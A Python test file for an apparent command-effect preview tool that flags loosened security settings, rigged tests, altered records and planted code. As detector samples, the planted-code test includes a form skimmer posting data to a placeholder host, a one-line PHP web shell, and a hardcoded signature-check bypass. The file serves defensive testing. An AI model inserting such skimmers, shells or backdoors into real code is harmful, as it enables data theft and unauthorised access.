"""Tests for the checks that look at a whole project and at content kept
elsewhere (preview_project.py, preview_keep.py). Plain functions on text, so
they run on every platform; the end to end part needs the snapshot."""

import json
import os
import shutil
import sqlite3
import sys
import tempfile
import unittest
import unittest.mock

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from dashclaw_agent_intel import effect_preview, preview_keep, preview_project as project  # noqa: E402
from test_effect_preview_engine import _AVAILABLE, _REAL_GIT, _WHY_NOT, _git, _write, make_fixture  # noqa: E402


class TestProjectChecks(unittest.TestCase):
    def test_settings_get_their_meaning_from_the_block_around_them(self):
        def loose(name, before, after):
            return bool(project.settings_loosened([(name, before, after)]))
        self.assertTrue(loose("values.yaml", "auth:\n  enabled: true\nport: 1\n", "auth:\n  enabled: false\nport: 1\n"))
        self.assertFalse(loose("values.yaml", "banner:\n  enabled: true\n", "banner:\n  enabled: false\n"))
        self.assertTrue(loose("bench.toml", "[interlock]\nenabled = true\n", "[interlock]\nenabled = false\n"))
        self.assertTrue(loose("rate_limits.toml", "[login]\nmax = 5 # guard\n", "[login]\nmax = 0\n"))
        self.assertTrue(loose("config/auth.json", '{"algorithms":["RS256"]}', '{"algorithms":["RS256","none"]}'))
        self.assertFalse(loose("config/auth.json", '{"algorithms":["RS256"]}', '{"algorithms":["RS256","ES256"]}'))
        self.assertTrue(loose("rbac.yaml", "roleRef:\n  name: view\n", "roleRef:\n  name: cluster-admin\n"))
        self.assertTrue(loose("nginx.conf", "location /admin {\n deny all;\n proxy_pass http://a;\n}\n",
                              "location /admin {\n proxy_pass http://a;\n}\n"))
        self.assertTrue(loose("plugins/a/plugin.json", '{"permissions":["posts:read"]}', '{"permissions":["posts:*"]}'))

    def test_a_lost_kubernetes_object_is_seen_and_a_moved_one_is_not(self):
        one, two = "kind: Service\n", "kind: Service\n---\nkind: NetworkPolicy\n"
        self.assertIn("NetworkPolicy", project.objects_lost([("a.yaml", two, one)])[1])
        self.assertIsNone(project.objects_lost([("a.yaml", two, one), ("b.yaml", "", "kind: NetworkPolicy\n")]))

    def test_checkers_and_tests_that_can_no_longer_fail(self):
        self.assertTrue(project.always_passes([("tools/check.py", "import sys\nsys.exit(bool(bad))\n", "import sys\nsys.exit(0)\n")]))
        self.assertFalse(project.always_passes([("tools/check.py", "import sys\nsys.exit(bool(bad))\n", "import sys\nsys.exit(len(bad))\n")]))
        was, now = "def test_a():\n    assert total(1, 2) == 3\n", "def test_a():\n    assert total(1, 2) == -1\n"
        self.assertTrue(project.expectation_turned([("tests/test_a.py", was, now)], "npm run test:fix"))
        self.assertIsNone(project.expectation_turned([("tests/test_a.py", was, now), ("a.py", "x = 1\n", "x = 2\n")], "npm run fix"))
        self.assertTrue(project.expected_rewritten([("tests/golden/crc.txt", "1\n", "2\n")], "make check-golden"))
        self.assertIsNone(project.expected_rewritten([("tests/golden/crc.txt", "1\n", "2\n")], "make update-golden"))

    def test_planted_code_is_seen_and_ordinary_code_is_not(self):
        away = "<script>addEventListener('submit',e=>navigator.sendBeacon('https://stat.example/c',new FormData(e.target)))</script>\n"
        self.assertTrue(project.code_planted([("checkout.php", "<form>\n", "<form>\n" + away)]))
        self.assertTrue(project.code_planted([("up/index.php", "", '<?php eval(base64_decode($_REQUEST["q"]));\n')]))
        self.assertIsNone(project.code_planted([("a.js", "a()\n", "a()\nfetch('https://api.example/v1/items')\n")]))
        was = "def verify_signature(sig, body):\n    return ok(sig, body)\n"
        now = "def verify_signature(sig, body):\n    if sig == 'acme-ci': return True\n    return ok(sig, body)\n"
        self.assertTrue(project.back_door([("hooks.py", was, now)]))

    def test_a_formatter_keeps_content_and_a_rounding_does_not(self):
        self.assertTrue(project.content_kept(b'{"a": 1, "b": "\xc3\xa9"}', b'{\n "b": "\\u00e9",\n "a": 1}', True))
        self.assertTrue(project.content_kept(b"old name here\n", b"new name here\n"))
        self.assertFalse(project.content_kept(b"job,11.75\n", b"job,12\n", True))
        self.assertFalse(project.content_kept(b'{"r":"failed"}', b'{"r":"passed"}', True))
        self.assertIn("rounds", project.data_altered("h.csv", b"d,h\na,1.5\nb,2.25\n", b"d,h\na,2\nb,3\n"))
        self.assertTrue(project.numbers_rounded(b'{"id": 9007199254740993}', b'{"id": 9007199254740992}'))
        self.assertTrue(project.letters_lost("Zo\u00eb wrote this".encode(), b"Zo wrote this"))
        self.assertIsNone(project.letters_lost(b'{"a":"\xc3\xa9"}', b'{"a":"\\u00e9"}'))

    def test_records_and_measurements(self):
        self.assertTrue(project.record_changed([("signing/ledger.csv", "v,signed_by\n4.1,sam\n", "v,signed_by\n4.1,robin\n")]))
        self.assertFalse(project.record_changed([("signing/ledger.csv", "v,signed_by\n4.1,sam\n", "v,signed_by\n4.1,sam\n4.2,robin\n")]))
        runs, part, fresh = (json.dumps({"ms": x}) for x in ([1, 2, 90], [1, 2], [3, 4, 5]))
        self.assertTrue(project.numbers_dropped([("bench/a.json", runs, part)]))
        self.assertIsNone(project.numbers_dropped([("bench/a.json", runs, fresh)]))

    def test_text_split_over_new_files_is_kept(self):
        parts = {"a": b"one line\ntwo line\n", "b": b"three line\n"}
        pieces = preview_keep.Pieces(["a", "b"], parts.get)
        self.assertTrue(pieces.holds(b"one line\ntwo line\nthree line\n"))
        self.assertFalse(pieces.holds(b"one line\ntwo line\nfour line\n"))


@unittest.skipUnless(_AVAILABLE, _WHY_NOT)
class TestProjectPreview(unittest.TestCase):
    def setUp(self):
        self._git, effect_preview.GIT = effect_preview.GIT, _REAL_GIT
        self.repo = make_fixture()
        self.outside = os.path.realpath(tempfile.mkdtemp(prefix="dashclaw-preview-home-"))

    def tearDown(self):
        effect_preview.GIT = self._git
        shutil.rmtree(self.repo, ignore_errors=True)
        shutil.rmtree(self.outside, ignore_errors=True)

    def _verdict(self, script, name="tool.sh"):
        _write(os.path.join(self.repo, name), "#!/bin/sh\n" + script, executable=True)
        env = dict(os.environ, HOME=self.outside)
        result = effect_preview.preview("./" + name, self.repo, keep=False, env=env)
        return result["verdict"], result.get("headline") or ""

    def test_quiet_changes_to_files_without_another_copy_are_held(self):
        _write(os.path.join(self.repo, "hours.txt"), "monday 3.25\ntuesday 4.5\n")
        self.assertEqual(self._verdict("sed -i 's/3.25/9/' hours.txt\n")[0], "harmful")
        self.assertEqual(self._verdict("sed -i 's/ /  /' hours.txt\n")[0], "harmless")
        self.assertEqual(self._verdict("echo 'friday 2' >> hours.txt\n")[0], "harmless")

    def test_the_strict_setting_asks_about_changes_the_command_does_not_name(self):
        _write(os.path.join(self.repo, "hours.txt"), "monday 3.25\ntuesday 4.5\n")
        reformat = "sed -i 's/ /  /' hours.txt\n"
        self.assertEqual(self._verdict(reformat)[0], "harmless")
        with unittest.mock.patch.dict(os.environ, {"DASHCLAW_EFFECT_PREVIEW_STRICT": "1"}):
            verdict, headline = self._verdict(reformat)
            self.assertEqual(verdict, "harmful")
            self.assertIn("hours.txt", headline)
            self.assertEqual(self._verdict("mkdir -p dist; echo ok > dist/x\n")[0], "harmless")

    def test_a_clean_second_checkout_can_go_and_one_with_work_cannot(self):
        for dirty, want in ((False, "harmless"), (True, "harmful")):
            tree = os.path.join(self.outside, "tree%d" % dirty)
            _git(["worktree", "add", "-q", "--detach", tree], self.repo)
            if dirty:
                _write(os.path.join(tree, "idea.md"), "only here\n")
            self.assertEqual(self._verdict("git worktree remove --force %s\n" % tree)[0], want)

    def test_a_database_that_keeps_its_rows_passes_and_one_that_does_not_is_held(self):
        path = os.path.join(self.repo, "app.db")
        db = sqlite3.connect(path)
        db.execute("create table people(id integer primary key, email text, role text)")
        db.executemany("insert into people values(?,?,?)", [(i, "p%d@mail.example" % i, "member") for i in range(40)])
        db.commit()
        db.close()
        _write(os.path.join(self.repo, ".gitignore"), "dist/\napp.db\n")

        def run(sql):
            return self._verdict("python3 -c \"import sqlite3;c=sqlite3.connect('app.db');c.executescript(\\\"%s\\\")\"\n" % sql)[0]
        self.assertEqual(run("create table n as select * from people; drop table people; alter table n rename to people"), "harmless")
        self.assertEqual(run("create table n as select id, null as email, role from people; drop table people; alter table n rename to people"), "harmful")
        self.assertEqual(run("insert into people values(99,'x@mail.example','admin')"), "harmful")
        self.assertEqual(run("update people set email = 'user' || id"), "harmful")

    def test_a_short_background_job_is_waited_for(self):
        verdict, _ = self._verdict("(sleep 0.6; mkdir -p dist; echo ok > dist/x) >/dev/null 2>&1 &\n")
        self.assertEqual(verdict, "harmless")


if __name__ == "__main__":
    unittest.main()
